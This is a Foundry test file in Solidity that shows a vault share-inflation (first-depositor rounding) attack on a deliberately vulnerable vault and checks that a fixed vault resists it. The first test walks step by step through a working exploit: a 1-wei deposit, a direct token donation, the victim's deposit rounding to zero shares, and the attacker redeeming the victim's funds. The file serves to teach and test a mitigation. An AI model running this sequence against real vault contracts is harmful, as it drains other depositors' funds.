// SPDX-License-Identifier: MIT
pragma solidity ^0.8.24;

import "forge-std/Test.sol";
import "../vault-rounding/src/VulnerableVault.sol";

contract MockERC20 is IERC20Minimal {
    mapping(address => uint256) public balanceOf;
    mapping(address => mapping(address => uint256)) public allowance;

    function mint(address to, uint256 amount) external {
        balanceOf[to] += amount;
    }

    function approve(address spender, uint256 amount) external returns (bool) {
        allowance[msg.sender][spender] = amount;
        return true;
    }

    function transfer(address to, uint256 amount) external returns (bool) {
        require(balanceOf[msg.sender] >= amount, "bal");
        balanceOf[msg.sender] -= amount;
        balanceOf[to] += amount;
        return true;
    }

    function transferFrom(address from, address to, uint256 amount) external returns (bool) {
        require(balanceOf[from] >= amount, "bal");
        uint256 allowed = allowance[from][msg.sender];
        require(allowed >= amount, "allowance");
        allowance[from][msg.sender] = allowed - amount;
        balanceOf[from] -= amount;
        balanceOf[to] += amount;
        return true;
    }
}

contract VaultRoundingTest is Test {
    MockERC20 token;
    VulnerableVault vulnVault;
    FixedVault fixedVault;

    address attacker = makeAddr("attacker");
    address victim = makeAddr("victim");

    function setUp() public {
        token = new MockERC20();
        vulnVault = new VulnerableVault(token);
        fixedVault = new FixedVault(token);

        token.mint(attacker, 1000e18);
        token.mint(victim, 1000e18);
    }

    function test_InflationAttack_Vulnerable() public {
        vm.startPrank(attacker);
        token.approve(address(vulnVault), type(uint256).max);
        vulnVault.deposit(1);
        token.transfer(address(vulnVault), 100e18);
        vm.stopPrank();

        vm.startPrank(victim);
        token.approve(address(vulnVault), type(uint256).max);
        uint256 victimShares = vulnVault.deposit(50e18);
        vm.stopPrank();

        assertEq(victimShares, 0, "victim got 0 shares");
        assertEq(vulnVault.shares(victim), 0);

        uint256 balBefore = token.balanceOf(attacker);
        vm.prank(attacker);
        vulnVault.redeem(1);
        uint256 profit = token.balanceOf(attacker) - balBefore;

        assertGt(profit, 149e18, "attacker drained victim funds");
    }

    function test_InflationAttack_Mitigated() public {
        vm.startPrank(attacker);
        token.approve(address(fixedVault), type(uint256).max);
        fixedVault.deposit(1);
        token.transfer(address(fixedVault), 100e18);
        vm.stopPrank();

        vm.startPrank(victim);
        token.approve(address(fixedVault), type(uint256).max);
        uint256 victimShares = fixedVault.deposit(50e18);
        vm.stopPrank();

        assertGt(victimShares, 0, "victim receives non-zero shares");
    }
}